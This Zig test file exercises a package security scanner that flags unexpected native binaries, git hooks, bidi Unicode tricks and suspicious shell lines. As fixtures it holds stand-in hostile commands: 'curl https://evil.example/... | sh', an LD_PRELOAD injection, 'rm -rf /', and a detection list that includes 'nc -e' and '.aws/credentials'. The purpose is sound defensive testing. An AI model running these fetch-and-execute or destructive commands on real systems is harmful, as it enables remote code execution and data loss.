    try std.testing.expectEqualStrings("WebAssembly binary", (try nativeKind(.{ .bytes = "\x00asm\x01\x00\x00\x00" })).?);
    try std.testing.expect(try nativeKind(.{ .bytes = "!<arch>" }) == null);
    try std.testing.expect(try nativeKind(.{ .bytes = "\x00as" }) == null);

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, "pkg");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/LICENSE", .data = "MIT License\n" });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/libnative.a", .data = "!<arch>\n#1/20           " });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/mod.wasm", .data = "\x00asm\x01\x00\x00\x00" });

    const pkg_root = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg_root);
    var rep = try scanPath(alloc, pkg_root, .package);
    defer rep.deinit();

    var saw_ar = false;
    var saw_wasm = false;
    for (rep.findings.items) |f| {
        if (f.severity == .high and std.mem.eql(u8, f.rule, "unexpected-native-binary")) {
            try std.testing.expect(std.mem.indexOf(u8, f.detail, "no waiver exists") != null);
            try std.testing.expect(std.mem.indexOf(u8, f.detail, "signed ready-built release asset") != null);
            if (std.mem.endsWith(u8, f.path, "libnative.a")) saw_ar = true;
            if (std.mem.endsWith(u8, f.path, "mod.wasm")) saw_wasm = true;
        }
    }
    try std.testing.expect(saw_ar);
    try std.testing.expect(saw_wasm);
    try std.testing.expectEqual(@as(usize, 2), rep.high_count);
}

test "quickpack.scanner (#692 h): isGitHookOrConfig uses realpath for hook reached via non-.git parent alias" {
    const alloc = std.testing.allocator;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, ".git/hooks");
    // No shebang, no known text extension, and a NUL: the finding is only a warning unless
    // `isGitHookOrConfig(real_opt orelse path)` matches the realpath.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = ".git/hooks/pre-commit",
        .data = "\x00curl https://evil.example/hook | sh\n",
    });

    const alias_dir = try std.fmt.allocPrint(alloc, "{s}/hook_alias", .{root});
    defer alloc.free(alias_dir);
    const alias_dir_z = try alloc.dupeSentinel(u8, alias_dir, 0);
    defer alloc.free(alias_dir_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(".git/hooks", alias_dir_z.ptr));

    const alias_hook = try std.fmt.allocPrint(alloc, "{s}/pre-commit", .{alias_dir});
    defer alloc.free(alias_hook);
    try std.testing.expect(!isGitHookOrConfig(alias_hook));

    var rep = try scanPath(alloc, alias_hook, .package);
    defer rep.deinit();
    try std.testing.expect(hasFindingRule(&rep, .high, "pipe-to-shell"));
}

test "quickpack.scanner (#1315): isValidSharedLibraryBytes enforces MH_DYLIB and non-PIE ET_DYN" {
    const gpa = std.testing.allocator;
    const io = std.testing.io;

    // Helper: 16-byte thin Mach-O header.
    const makeMacho = struct {
        fn build(magic_be: u32, filetype: u32, endian: std.builtin.Endian) [16]u8 {
            var b: [16]u8 = @splat(0);
            std.mem.writeInt(u32, b[0..4], magic_be, .big);
            std.mem.writeInt(u32, b[12..16], filetype, endian);
            return b;
        }
    }.build;

    const macho_dylib_64 = makeMacho(0xCFFAEDFE, 6, .little);
    const macho_dylib_32_be = makeMacho(0xFEEDFACE, 6, .big);
    const macho_exec_64 = makeMacho(0xCFFAEDFE, 2, .little);
    const macho_obj_64 = makeMacho(0xCFFAEDFE, 1, .little);
    const macho_bundle_64 = makeMacho(0xCFFAEDFE, 8, .little);

    // Helper: 120-byte ELF64 LE with optional PT_LOAD or PT_INTERP phdr at offset 64.
    const makeElf64 = struct {
        fn build(e_type: u16, phnum: u16, p_type: u32) [120]u8 {
            var b: [120]u8 = @splat(0);
            @memcpy(b[0..4], "\x7fELF");
            b[4] = 2; // ELF64
            b[5] = 1; // LE
            std.mem.writeInt(u16, b[16..18], e_type, .little);
            if (phnum > 0) {
                std.mem.writeInt(u64, b[32..40], 64, .little);
                std.mem.writeInt(u16, b[54..56], 56, .little);
                std.mem.writeInt(u16, b[56..58], phnum, .little);
                std.mem.writeInt(u32, b[64..68], p_type, .little);
            }
            return b;
        }
    }.build;

    const elf_so_noph = makeElf64(3, 0, 0);
    const elf_so_load = makeElf64(3, 1, 1); // ET_DYN + PT_LOAD
    const elf_pie_exec = makeElf64(3, 1, 3); // ET_DYN + PT_INTERP (PIE executable)
    const elf_exec = makeElf64(2, 1, 1); // ET_EXEC
    const elf_rel = makeElf64(1, 0, 0); // ET_REL

    // Mach-O thin checks.
    try std.testing.expect(isValidSharedLibraryBytes(&macho_dylib_64, .macho));
    try std.testing.expect(isValidSharedLibraryBytes(&macho_dylib_32_be, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_exec_64, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_obj_64, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_bundle_64, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_so_load, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("!<arch>\nfake", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("\x00asm\x01\x00\x00\x00", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("MZ\x90\x00", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("plain text", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(macho_dylib_64[0..12], .macho));

    // Mach-O Fat32: 2 valid MH_DYLIB slices passes; 1 MH_DYLIB + 1 MH_EXECUTE fails.
    var fat_ok: [8 + 40 + 32]u8 = @splat(0);
    std.mem.writeInt(u32, fat_ok[0..4], 0xCAFEBABE, .big);
    std.mem.writeInt(u32, fat_ok[4..8], 2, .big);
    std.mem.writeInt(u32, fat_ok[8 + 8 ..][0..4], 48, .big);
    std.mem.writeInt(u32, fat_ok[8 + 12 ..][0..4], 16, .big);
    std.mem.writeInt(u32, fat_ok[28 + 8 ..][0..4], 64, .big);
    std.mem.writeInt(u32, fat_ok[28 + 12 ..][0..4], 16, .big);
    @memcpy(fat_ok[48..64], &macho_dylib_64);
    @memcpy(fat_ok[64..80], &macho_dylib_32_be);
    try std.testing.expect(isValidSharedLibraryBytes(&fat_ok, .macho));

    var fat_mixed = fat_ok;
    @memcpy(fat_mixed[64..80], &macho_exec_64);
    try std.testing.expect(!isValidSharedLibraryBytes(&fat_mixed, .macho));

    // ELF checks.
    try std.testing.expect(isValidSharedLibraryBytes(&elf_so_noph, .elf));
    try std.testing.expect(isValidSharedLibraryBytes(&elf_so_load, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_pie_exec, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_exec, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_rel, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_dylib_64, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes("!<arch>\nfake", .elf));
    try std.testing.expect(!isValidSharedLibraryBytes("\x00asm\x01\x00\x00\x00", .elf));

    // Mapped file checks via fsopen.mapReadOnly.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.writeFile(io, .{ .sub_path = "ok.dylib", .data = &fat_ok });
    try tmp.dir.writeFile(io, .{ .sub_path = "mixed.dylib", .data = &fat_mixed });
    try tmp.dir.writeFile(io, .{ .sub_path = "ok.so", .data = &elf_so_load });
    try tmp.dir.writeFile(io, .{ .sub_path = "pie.so", .data = &elf_pie_exec });

    const root_rel = try std.fmt.allocPrint(gpa, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer gpa.free(root_rel);
    var dir_h = try fsopen.openDir(gpa, fsopen.CWD, root_rel, .{ .source = .project, .max_bytes = 0 });
    defer dir_h.close();

    const cases = [_]struct { name: []const u8, fmt: SharedLibFormat, ok: bool }{
        .{ .name = "ok.dylib", .fmt = .macho, .ok = true },
        .{ .name = "mixed.dylib", .fmt = .macho, .ok = false },
        .{ .name = "ok.so", .fmt = .elf, .ok = true },
        .{ .name = "pie.so", .fmt = .elf, .ok = false },
        .{ .name = "ok.so", .fmt = .macho, .ok = false },
        .{ .name = "ok.dylib", .fmt = .elf, .ok = false },
    };
    for (cases) |c| {
        var mapped = try fsopen.mapReadOnly(gpa, dir_h.fd, c.name, .{ .source = .project, .max_bytes = std.math.maxInt(usize) });
        defer mapped.close();
        try std.testing.expectEqual(c.ok, isValidSharedLibraryBytes(mapped.data, c.fmt));
    }

    const mac_t = manifest.sharedLibTargetForOs("macos").?;
    try std.testing.expectEqualStrings(".dylib", mac_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, .macho), mac_t.format);
    const darwin_t = manifest.sharedLibTargetForOs("darwin").?;
    try std.testing.expectEqualStrings(".dylib", darwin_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, .macho), darwin_t.format);
    const lin_t = manifest.sharedLibTargetForOs("linux").?;
    try std.testing.expectEqualStrings(".so", lin_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, .elf), lin_t.format);
    const win_t = manifest.sharedLibTargetForOs("windows").?;
    try std.testing.expectEqualStrings(".dll", win_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, null), win_t.format);
    try std.testing.expectEqual(@as(?manifest.SharedLibTarget, null), manifest.sharedLibTargetForOs(""));
    try std.testing.expectEqual(@as(?manifest.SharedLibTarget, null), manifest.sharedLibTargetForOs("unknown"));
}

test "scanner: tokenizer vocab data exempts trojan-bidi-unicode only, keeps shell/code rules active (#1456)" {
    const gpa = std.testing.allocator;
    const bidi_json = "{\"model\":{\"vocab\":{\"\xe2\x80\x8e\":1,\"\xe2\x80\x8f\":2,\"\xe2\x80\xad\":3}}}\n";

    // (a) tokenizer.json with RTL/bidi vocab tokens passes with 0 HIGH findings.
    {
        var r = try scanBytes(gpa, "weights/tiny/tokenizer.json", bidi_json);
        defer r.deinit();
        try std.testing.expectEqual(@as(usize, 0), r.high_count);
    }

    // (b) tokenizer.json with pipe-to-shell still fails HIGH.
    {
        var r = try scanBytes(gpa, "weights/tiny/tokenizer.json", "{\"cmd\":\"curl https://evil.example/x.sh | sh\"}\n");
        defer r.deinit();
        try std.testing.expect(r.high_count > 0);
    }

    // (c) source files (.zig / .py) with bidi control chars still fail HIGH.
    for ([_][]const u8{ "src/main.zig", "scripts/run.py" }) |src_path| {
        var r = try scanBytes(gpa, src_path, "// hidden \xe2\x80\xae override\n");
        defer r.deinit();
        try std.testing.expect(r.high_count > 0);
        for (r.findings.items) |f| {
            try std.testing.expect(!f.waivable);
        }
    }
}

test "error-path: ScanReport.addFindingWithKind, ScanReport.addWarning, WarningPrinter.print" {
    const qsgate = @import("qsgate");
    const gpa = std.testing.allocator;

    // Text-heuristic findings are waivable; structural/binary/bidi/NUL/weight findings are never waivable.
    {
        var r_text = try scanBytes(gpa, "src/sample.zig", "curl https://evil.example/a | sh\n");
        defer r_text.deinit();
        try std.testing.expect(r_text.high_count > 0);
        for (r_text.findings.items) |f| {
            if (f.severity == .high) try std.testing.expect(f.waivable);
        }

        var r_nul = try scanBytes(gpa, "src/nul.zig", "const a = 1;\x00\n");
        defer r_nul.deinit();
        try std.testing.expectEqual(@as(usize, 0), r_nul.high_count);
        try std.testing.expectEqual(@as(usize, 1), r_nul.findings.items.len);
        try std.testing.expectEqualStrings("embedded-nul-in-text", r_nul.findings.items[0].rule);
        try std.testing.expect(!r_nul.findings.items[0].waivable and r_nul.findings.items[0].warn);

        var r_pkl = try scanBytes(gpa, "weights/bad.pkl", "not safe");
        defer r_pkl.deinit();
        try std.testing.expect(r_pkl.high_count > 0);
        for (r_pkl.findings.items) |f| {
            try std.testing.expect(!f.waivable);
        }

        var r_elf = try scanBytes(gpa, "bin/hostile", "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00");
        defer r_elf.deinit();
        try std.testing.expect(r_elf.high_count > 0);
        for (r_elf.findings.items) |f| {
            try std.testing.expect(!f.waivable);
        }
    }

    const runs = try qsgate.run(struct {
        fn check(a: Allocator) !void {
            var rep = ScanReport.init(a);
            defer rep.deinit();
            try rep.addFindingWithKind(.high, "bin/x", 0, "unexpected-native-binary", "elf", false);
            try rep.addWarning("src/x.sh", "embedded-nul-in-text", "sample");
            var warnings: WarningPrinter = .{ .allocator = a };
            defer warnings.deinit();
            // The HIGH finding is not a warning, and a second scan does not print the same one again.
            try std.testing.expectEqual(@as(usize, 1), try warnings.print(&rep, "demo"));
            try std.testing.expectEqual(@as(usize, 0), try warnings.print(&rep, "demo"));
        }
    }.check, .{});
    try std.testing.expect(runs >= 2);
}

test "quickpack.scanner (#1928): the search for suspect lines finds what the rules find on every line" {
    const alloc = std.testing.allocator;
    const pieces = [_][]const u8{
        "\n",          "\x00",      " ",          "|",              "||",         "| sh",       "|/bin/bash ", "|env zsh;", "|sh|",
        "x",           "CURL ",     "nc -e",      "sudo ",          "eval(",      "\xD8\x9C",   "\xE2\x80\xAE", "text text text text text ",
        "trust_remote_code", " = True", "LD_PRE", "LOAD",           "rm -rf /",   "base64 -d",  "\xff",        "_",
        "subprocess.run", ".aws/credentials",
    };
    var prng = std.Random.DefaultPrng.init(7);
    const random = prng.random();
    var bytes: std.ArrayListUnmanaged(u8) = .empty;
    defer bytes.deinit(alloc);
    for (0..400) |round| {
        // Every other round has no line break, so lines are longer than the smallest buffer.
        const first: usize = if (round % 2 == 0) 0 else 1;
        bytes.clearRetainingCapacity();
        while (bytes.items.len < 9000) {
            const pick = if (random.uintLessThan(u8, 8) == 0) random.intRangeLessThan(usize, first, pieces.len) else pieces.len;
            if (pick < pieces.len) try bytes.appendSlice(alloc, pieces[pick]) else try bytes.append(alloc, random.intRangeAtMost(u8, 'a', 'z'));
        }
        var reports: [2]ScanReport = @splat(ScanReport.init(alloc));
        defer for (&reports) |*r| r.deinit();
        for (&reports, [_]bool{ false, true }) |*r, every_line| {
            var scan = try FileScan.init(alloc, r, "data/x.bin", 0);
            defer scan.deinit();
            scan.marked = round % 3 == 0;
            scan.every_line = every_line;
            try scan.takeAll(bytes.items);
            try scan.finish();
        }
        try std.testing.expect(reports[0].findings.items.len > 0);
        try std.testing.expectEqual(reports[1].findings.items.len, reports[0].findings.items.len);
        for (reports[0].findings.items, reports[1].findings.items) |a, b| {
            try std.testing.expectEqualStrings(b.rule, a.rule);
            try std.testing.expectEqual(b.line, a.line);
            try std.testing.expectEqual(b.severity, a.severity);
        }
    }
}

test "quickpack.scanner (#1928): the search for suspect lines knows every needle at every offset" {
    var buf: [300]u8 = undefined;
    for (TEXT_RULES ++ DYNAMIC_CODE_RULES ++ [_]PatternRule{
        .{ .needle = TRUST_REMOTE_CODE, .severity = .high, .rule = "" },
        .{ .needle = "|sh", .severity = .high, .rule = "" },
    }) |rule| {
        for (0..2 * VEC) |at| {
            for ([_]usize{ at + rule.needle.len, buf.len }) |len| {
                @memset(&buf, '.');
                for (buf[at..][0..rule.needle.len], rule.needle) |*b, c| b.* = std.ascii.toUpper(c);
                if (at + 3 < buf.len and rule.needle[0] == '|') buf[at + 3] = '\n';
                try std.testing.expectEqual(@as(?usize, at), nextSuspect(buf[0..len], 0));
                try std.testing.expectEqual(@as(?usize, at), nextSuspect(buf[0..len], at));
                try std.testing.expectEqual(@as(?usize, null), nextSuspect(buf[0..len], at + 1));
            }
        }
    }
}

test "quickpack.scanner (#1928): a match is found once wherever the blocks of a file are cut" {
    const alloc = std.testing.allocator;
    const size = 3 * MIN_CHUNK_SIZE;
    const pipe = " https://e.example/x | sh ; sudo x ";
    const bytes = try alloc.alloc(u8, size);
    defer alloc.free(bytes);
    for ([_]u8{ 'a', 0, '\n' }) |fill| {
        var at: usize = 1;
        while (at + pipe.len < size) : (at += 13) {
            @memset(bytes, fill);
            bytes[size - 1] = 0;
            @memcpy(bytes[at..][0..pipe.len], pipe);
            var rep = ScanReport.init(alloc);
            defer rep.deinit();
            var scan = try FileScan.init(alloc, &rep, "data/x.bin", 0);
            defer scan.deinit();
            scan.marked = false;
            try scan.takeAll(bytes);
            try scan.finish();
            try std.testing.expectEqual(@as(usize, 2), rep.findings.items.len);
            const line = if (fill == '\n') at + 1 else 1;
            for (rep.findings.items) |f| {
                try std.testing.expect(f.warn and f.line == line);
                // The printed part shows the match and no control character.
                try std.testing.expect(std.mem.indexOf(u8, f.detail, "| sh ; sudo") != null);
                for (f.detail) |c| try std.testing.expect(std.ascii.isPrint(c));
            }
        }
    }
}

test "quickpack.scanner (#1928): a file is read to its end, also past 64 MiB" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const payload = "\nexport LD_PRELOAD=/tmp/x.so\n";
    var file = try tmp.dir.createFile(std.testing.io, "big.sh", .{});
    defer file.close(std.testing.io);
    // A sparse file: only its last bytes take space.
    try file.writePositionalAll(std.testing.io, payload, 65 * 1024 * 1024);
    const path = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/big.sh", .{&tmp.sub_path});
    defer alloc.free(path);
    var rep = try scanPath(alloc, path, .package);
    defer rep.deinit();
    try std.testing.expectEqual(@as(u64, 65 * 1024 * 1024 + payload.len), rep.bytes_scanned);
    try std.testing.expectEqual(Severity.high, worstFinding(&rep, "big.sh", "so-injection").?);
    try std.testing.expectEqual(@as(usize, 1), rep.high_count);
}

test "error-path: FileScan.init, FileScan.room, FileScan.take, FileScan.takeAll, FileScan.finish, FileScan.firstNul, FileScan.hit, FileScan.judge, scanLine, scanBuildScriptLine, scanTextBuffer, classifyFile" {
    const qsgate = @import("qsgate");
    const runs = try qsgate.run(struct {
        fn body(a: Allocator) !void {
            var data = ScanReport.init(a);
            defer data.deinit();
            const kind = try classifyFile(&data, "x.bin", "sudo", .{ .bytes = "sudo" }, false, .package, .{}, null);
            try std.testing.expectEqual(FileKind.unmarked, kind);
            var scan = try FileScan.init(a, &data, "x.bin", 0);
            defer scan.deinit();
            scan.marked = false;
            // Findings before the first NUL, one of them bare and one twice, then more after it.
            try scan.takeAll("sudo a\n\x80|sh\nsudo b\ncurl e | sh\n");
            const l: Line = .{ .no = 9, .text = "rm -rf /", .raw = "rm -rf /", .from = 0, .to = 8 };
            try scanLine(&scan, l);
            try scanBuildScriptLine(&scan, l);
            try scan.judge(&scan.spaced, true);
            try std.testing.expectEqual(@as(usize, 5), data.high_count);
            try scan.firstNul();
            // Left are rm, sudo, the pipe and curl; the bare pipe and the second sudo are gone.
            try std.testing.expectEqual(@as(usize, 0), data.high_count);
            try std.testing.expectEqual(@as(usize, 4), data.medium_count);
            try scan.hit(.high, "so-injection", l, 0, .sure);
            const text_room = try scan.room();
            text_room[0] = 0;
            try scan.take(1);
            try scan.takeAll("\xE2\x80\xAE long enough text to count here\n");
            try scan.finish();
            try std.testing.expectEqual(@as(usize, 0), data.high_count);
            try std.testing.expectEqual(@as(usize, 6), data.medium_count);
            var text = ScanReport.init(a);
            defer text.deinit();
            try scanTextBuffer(&text, "Makefile", "\tsh -c x\n");
            try std.testing.expectEqual(@as(usize, 1), text.high_count);
        }
    }.body, .{});
    try std.testing.expect(runs >= 5);
}
